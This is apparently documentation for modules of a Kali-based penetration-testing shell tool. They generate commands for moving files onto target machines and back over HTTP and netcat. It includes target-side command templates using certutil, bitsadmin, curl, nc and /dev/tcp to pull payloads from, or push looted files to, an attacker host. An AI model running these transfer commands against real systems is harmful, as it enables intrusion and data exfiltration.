# Loadable modules

A module is a loadable Zsh feature package stored under `II_MODULE_DIR`,
defaulting to `${II_ROOT}/module`. Modules are public commands owned by the Zsh
runtime; this route never starts the Go combo helper. Bundled modules follow the
`fast-<transport>-cmdgen` naming: [fast-http-cmdgen](#fast-http-cmdgen) and
[fast-nc-cmdgen](#fast-nc-cmdgen).

## Public interface

| Command | Behavior |
| --- | --- |
| `ii m` | Module help (same as `ii m -h`) |
| `ii m -h`, `ii m --help` | Module help via the normal help route |
| `ii ml [PATTERN]` | List modules; `PATTERN` filters names case-insensitively |
| `ii m ls [PATTERN]` | Same listing as `ii ml` |
| `ii m NAME [ARGS...]` | Invoke module `NAME`, passing all remaining arguments through |

`ii m ls` prints two lines per module: the name (blue when colors are enabled)
and its description text. A missing description prints an empty second line.
The name `ls` is reserved for listing. `-h`/`--help` anywhere in the argument
list is owned by ii help routing, not the module.

Status codes: unknown module name, invalid identity, or a missing entry
function return 2 with a stderr diagnostic; a missing module directory returns
1; runtime failures inside a module use the status the module returns.

## Module file contract

| Element | Rule |
| --- | --- |
| Location | `II_MODULE_DIR/NAME.zsh`, one file per module, no subdirectories in v1 |
| Name | `[a-z0-9]+(-[a-z0-9]+)*`; the basename without `.zsh` |
| Identity | First line is exactly `# ii-module: NAME` |
| Description | Optional first `# description:` line inside the leading comment block |
| Entry | Defines function `ii_module_NAME_run()` (dashes become underscores) |

Discovery lists regular, non-hidden `*.zsh` files sorted by name; symlinks and
other file types are ignored. A module loads lazily on first invocation: the
file is sourced once per shell, then the entry function runs in the calling
shell, so variable, cwd, and function changes persist (same ownership model as
ordinary payload execution). External binaries a module needs are checked at
invocation time, not at plugin load.

Persistent module state belongs in files under `$HOME/.config/ii/module/NAME/`,
not in tmux session variables: session `ii_*` values are the shared operational
store and are session-scoped, while module configuration is machine-local.

## Shared local-file picker (core)

Both bundled modules let the operator choose a local file (`lfile`) through one
shared fzf picker that lives in the core runtime, not in the modules:
`ii_zsh_pick_local_file <namespace> [label:pattern ...]` in
[ordinary_pick.zsh](../src/zsh/lib/ordinary_pick.zsh). It is sourced into every
ii shell and returns the selected path in `REPLY` (status 1 on cancel or when
fzf is missing).

The picker has two entry kinds: saved bins from
`$HOME/.config/ii/module/<namespace>/bins.tsv` (label and path, editable with
`a` add / `e` edit path / `d` delete) and the keyword entries passed by the
caller. Enter on a keyword runs `locate` over its pattern and opens a second
fzf over the results; the selection becomes the picked file. `locate` is a hard
dependency for that path. Non-tty shells drive its prompts through the
`II_PICK_PROMPTS` test hook (newline-separated answers).

A second shared helper, `ii_pick_method <module> <keyword> <label<TAB>command ...>`
in the same file, selects one of N labeled commands. With an empty keyword the
candidates are all entries; with a keyword they are the entries whose label
contains it (case-insensitive). One candidate is returned directly in `REPLY`
(no TUI); several open an fzf picker over exactly those candidates; zero
(keyword case) returns 2 with a stderr diagnostic. Cancel or missing fzf
returns 1. The selected label is also set in `II_PICK_METHOD_LABEL`. Both
bundled modules use it behind their `--pic`/`-pc` flag (see below).

Two more shared helpers back the module payload sets. `ii_pick_set_load
<set_root> <scan_rel> [strip_rel]` lists regular files under
`<set_root>/<scan_rel>` (sorted) and fills `II_PICK_SET_ENTRIES` with
`LABEL<TAB>TEMPLATE`, where TEMPLATE is the file's first line and LABEL is the
file path relative to `<set_root>` with `strip_rel` removed. `ii_pick_render
<template>` replaces every `${name}` token from the `II_PICK_VARS` associative
array (unknown tokens stay verbatim) and returns the result in `REPLY`.

## fast-http-cmdgen

Fast HTTP file delivery in both directions. `upload` serves a Kali file and
prints the target-side download command; `download` runs `uploadserver` on Kali
and prints the target-side upload command so the target pushes a file back.

```text
ii m fast-http-cmdgen upload   --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N] [--pic|-pc [KEYWORD]]
ii m fast-http-cmdgen download --shell (cmd|powershell|bash) [--rfile PATH] [--ldir DIR] [--lport N] [--pic|-pc [KEYWORD]]
```

`--shell` selects the target shell and is required. It chooses the printed
command block, the default `rdir`, and the path-joining style:

| Shell | Printed commands (payload-set labels) | Default rdir | RFILE join |
| --- | --- | --- | --- |
| `cmd` | `win/cmd/certutil`, `win/cmd/bitsadmin`, `win/cmd/powershell-iwr`, `win/cmd/wget`, `win/cmd/curl` | `%TEMP%` | backslash |
| `powershell` | `win/powershell/iwr`, `win/powershell/curl` | `$env:temp` | backslash, PS-expanding double quotes |
| `bash` | `lin/bash/wget`, `lin/bash/curl` | `/tmp` | forward slash |

### Payload set

The transfer methods are not hardcoded in the module; they live in a payload
set directory next to the module file:
`<module dir>/fast-http-cmdgen/payloads/<dir>/<os>/<shell>/<method>` (override
the root with `II_FHC_SET_DIR`). Each file is one command template whose first
line uses `${url}` and `${file}` tokens, rendered per invocation. The label
shown in the picker and used for keyword matching is the path relative to the
direction segment — e.g. `win/cmd/powershell-iwr` means "run iwr through
`powershell.exe -NoProfile -Command` from a cmd shell". Adding or editing a
method is a file edit; no module code change is needed.

Variable resolution for `lfile`, `rdir`, and `lport` is explicit flag first,
then the lowercase shell variable, then the live tmux `ii_` value. `lhost`
resolves the same way and is required; a missing `lhost` fails before any port
work. When `rdir` falls back to its shell default, an interactive shell prompts
for confirmation (Enter accepts, typing replaces it); non-interactive shells use
the resolved value without prompting.

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, ports 80 through 84 are probed in order with a real
bind test; the first free port wins. If all five fail, upload reports each port's
reason (in use / permission denied) and returns 1. Binding below 1024 requires
root or `net.ipv4.ip_unprivileged_port_start` at or below the port.

With no `lfile`, the shared core picker opens with saved bins from
`$HOME/.config/ii/module/fast-http-cmdgen/bins.tsv` and the module's keywords
(`nc64`, `nc32`, `kerberoas`).

The server is `python3 -m http.server PORT --bind 0.0.0.0 --directory DIR` in
the foreground, where DIR is the directory containing `lfile`; it serves that
whole directory (with listing) until Ctrl-C. The filename in the URL is
percent-encoded for space, `#`, `?`, and `&`.

### Download

`ii m fast-http-cmdgen download` is the reverse direction: Kali runs
`uploadserver` and the target pushes a file back. `--rfile` is the target file
path (flag first, then the lowercase shell variable, then the live tmux `ii_`
value) and is required; a bare filename is joined with the shell-default dir
(`%TEMP%`, `$env:temp`, or `/tmp`) and confirmed when interactive. The printed
command is `curl.exe -F "files=@<rfile>" <url>/upload` for `cmd`/`powershell`
and `curl -F ...` for `bash`.

The server is `uploadserver PORT --bind 0.0.0.0 --directory <ldir>` in the
foreground, where `<ldir>` defaults to `$PWD/ii-loot` (created if missing) and
is overridable with `--ldir`; it runs until Ctrl-C. Name collisions use
uploadserver's native auto-rename (`name (1).ext`, `name (2).ext`); no custom
renaming is applied. The module resolves the binary through `command -v` with a
`$HOME/.local/bin` fallback because that location is not on non-interactive
PATHs. Port policy and `lhost` resolution match upload.

On the Kali command line, quote Windows `rfile` values that contain backslashes
(e.g. `--rfile '%TEMP%\x.exe'`) so the shell does not consume them; an unquoted
backslash path can lose its separator and be misread as a bare filename.

### --pic / -pc

`--pic [KEYWORD]` (alias `-pc`) selects one transfer method from the payload
set above and copies just that target command to the clipboard (via
`ii_zsh_clip_copy`) instead of printing the whole block; the local server still
starts afterward. With no keyword and a single-method shell (e.g. download) it
copies directly; with several methods it opens the fzf picker over them. A
keyword narrows to the labels that contain it as a substring, so path segments
work too: `iwr` matches both `win/powershell/iwr` and `win/cmd/powershell-iwr`
(picker), while `powershell-iwr` or `cmd/certutil` pin one entry (direct copy).
One match copies directly, several open the picker over that subset, none
errors with status 2. The copied text is only the target-side command — the
thing to run on the target — never the Kali server line.

Sources: [fast-http-cmdgen module](../src/module/fast-http-cmdgen.zsh),
[contract](../test/contract/fast-http-cmdgen).

## fast-nc-cmdgen

Netcat file delivery in both directions, for targets where HTTP is filtered or
noisy. `upload` runs a local `nc` listener that streams a Kali file to the
target and prints the target-side receive commands; `download` prints the
target-side send commands and receives into `$PWD/ii-loot`. Without `--pic` all
of a shell's methods print; with `--pic` one is chosen and copied.

```text
ii m fast-nc-cmdgen upload   --shell (cmd|powershell|bash) [--nc-path PATH] [--lfile P] [--rdir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) [--nc-path PATH] [--rfile P] [--ldir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
```

`--nc-path` is the nc location **on the target** (flag first, then the lowercase
shell variable `nc_path`, then the live tmux `ii_` value). It is optional: when
unset it defaults to `nc.exe` for `cmd`/`powershell` and `nc` for `bash`. Only
the `nc` and `powershell-nc` methods reference it (as `${ncbin}`); `powercat`,
`dev-tcp`, and `busybox` use their own binary. The Kali-side backend always uses
`nc` from PATH.

Like fast-http-cmdgen, the methods come from a payload set next to the module
file: `<module dir>/fast-nc-cmdgen/payloads/<dir>/<mode>/<os>/<shell>/<method>`
(override with `II_FNC_SET_DIR`). Templates use `${ncbin}`, `${lhost}`,
`${port}`, and `${file}` tokens. In the default Kali-listens mode (`kl`) the
target connects:

| Shell | Methods (label) | Target command (upload / download) |
| --- | --- | --- |
| `cmd` | `win/cmd/nc`, `win/cmd/powershell-nc` | `<nc> LHOST PORT > rdir\file` / `<nc> -q 0 LHOST PORT < rfile`; `powershell-nc` wraps the same in `powershell.exe -NoProfile -Command "..."` |
| `powershell` | `win/powershell/nc`, `win/powershell/powercat` | `cmd /c "<nc> ..."` (PS 5.1 `>` is UTF-16LE and `<` unsupported) / `powercat.exe -c LHOST -p PORT -o\|-i rfile` |
| `bash` | `lin/bash/nc`, `lin/bash/dev-tcp`, `lin/bash/busybox` | `<nc> ... > rdir/file`; `dev-tcp` = `cat > rfile < /dev/tcp/LHOST/PORT`; `busybox` = `busybox nc ...` |

In target-listens mode (`tl`) the listen command is shell-agnostic, so its
entries live under the `any` shell segment: `<os>/any/nc` and `<os>/any/busybox`.

The download target command carries `-q 0` because traditional nc does not
half-close on stdin EOF: without it the sender (and therefore the Kali
listener) hangs after the transfer. The upload target needs no flag; it exits
when the Kali listener closes.

Variable resolution, the interactive default-`rdir` confirmation, and the
required `lhost` follow fast-http-cmdgen. With no `lfile`, the shared core
picker opens with saved bins from
`$HOME/.config/ii/module/fast-nc-cmdgen/bins.tsv` and the same keywords
(`nc64`, `nc32`, `kerberoas`).

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, a non-contiguous list of common nc/reverse-shell ports
is probed in order with a real bind test: 443, 1234, 4444, 8000, 8888, and
9000-9004; the first free port wins. If all fail, the module reports each
port's reason and returns 1.

The Kali listener is traditional netcat with `-q 0`: `nc -l -p PORT -q 0 < lfile`
(upload) or `nc -l -p PORT -q 0 > outfile` (download), in the foreground.
Verified on Kali nc v1.10: upload auto-exits both sides after the file is fully
sent; download auto-exits both sides once the target's `-q 0` sender quits.
Ctrl-C aborts at any time. Upload prints the local file's byte count (`wc -c`)
before listening; comparing it against the target file size verifies a complete
transfer.

Download lands in `$PWD/ii-loot` (created if missing), overridable with
`--ldir`. Unlike uploadserver, the nc listener writes one file per invocation,
so the module applies the same `(N)` auto-rename scheme itself: an existing
`report.exe` yields `report (1).exe`, then `report (2).exe`, and so on.

### --pic / -pc

Same selection model as fast-http-cmdgen: `--pic [KEYWORD]` (alias `-pc`) picks
one method from the payload set above, copies just that target command to the
clipboard, then starts the Kali backend. Keywords match the path labels, so a
bare `nc` matches both `win/cmd/nc` and `win/cmd/powershell-nc` (picker), while
`powershell-nc`, `dev-tcp`, or `cmd/nc` pin one entry (direct copy). One match
copies directly; several open the fzf picker over the matched subset (or the
full catalog with no keyword); none errors with status 2.

### --connect (TLKC)

By default (`kl`, Kali-listens-target-connects) Kali runs the `nc -l` listener
and the target dials it, so `lhost` is required and the local port is probed.
With `--connect` the direction flips to target-listens-kali-connects (`tl`):

- The **target** command becomes a listen form — `<nc> -l -p PORT > rfile`
  (upload) or `<nc> -l -p PORT < rfile` (download); only `nc` and `busybox` are
  offered, since the connect-only methods cannot listen.
- **Kali** dials the target instead of listening. It requires `rhost` (the
  target IP) rather than `lhost`, and retries the connect in a loop until the
  target listener accepts: a refused connect fails before any data flows, so the
  wait is safe and there is no partial-transfer risk. The port is an explicit
  `--lport` or `443` (no local bind test, since the listener is on the target).

`--pic` and `--connect` combine: the catalog is built for the chosen mode first.

Sources: [fast-nc-cmdgen module](../src/module/fast-nc-cmdgen.zsh),
[contract](../test/contract/fast-nc-cmdgen).

## Configuration

| Setting | Default / effect |
| --- | --- |
| `II_MODULE_DIR` | `${II_ROOT}/module`; set before sourcing to use another root. The root is replaced, not merged with the bundled directory. |
| `II_PICK_STATE_DIR` | `$HOME/.config/ii/module`; state root for the shared picker (per-module `bins.tsv` under `<dir>/<namespace>/`). Test hook. |
| `II_FHC_SET_DIR` | `<module dir>/fast-http-cmdgen/payloads`; alternate payload-set root for fast-http-cmdgen. |
| `II_FNC_SET_DIR` | `<module dir>/fast-nc-cmdgen/payloads`; alternate payload-set root for fast-nc-cmdgen. |

Sources: [module framework](../src/zsh/lib/ordinary_module.zsh),
[shared picker](../src/zsh/lib/ordinary_pick.zsh),
[dispatch](../src/zsh/lib/ordinary_runtime.zsh),
[static help](../help/module.txt),
[contract](../test/contract/module).
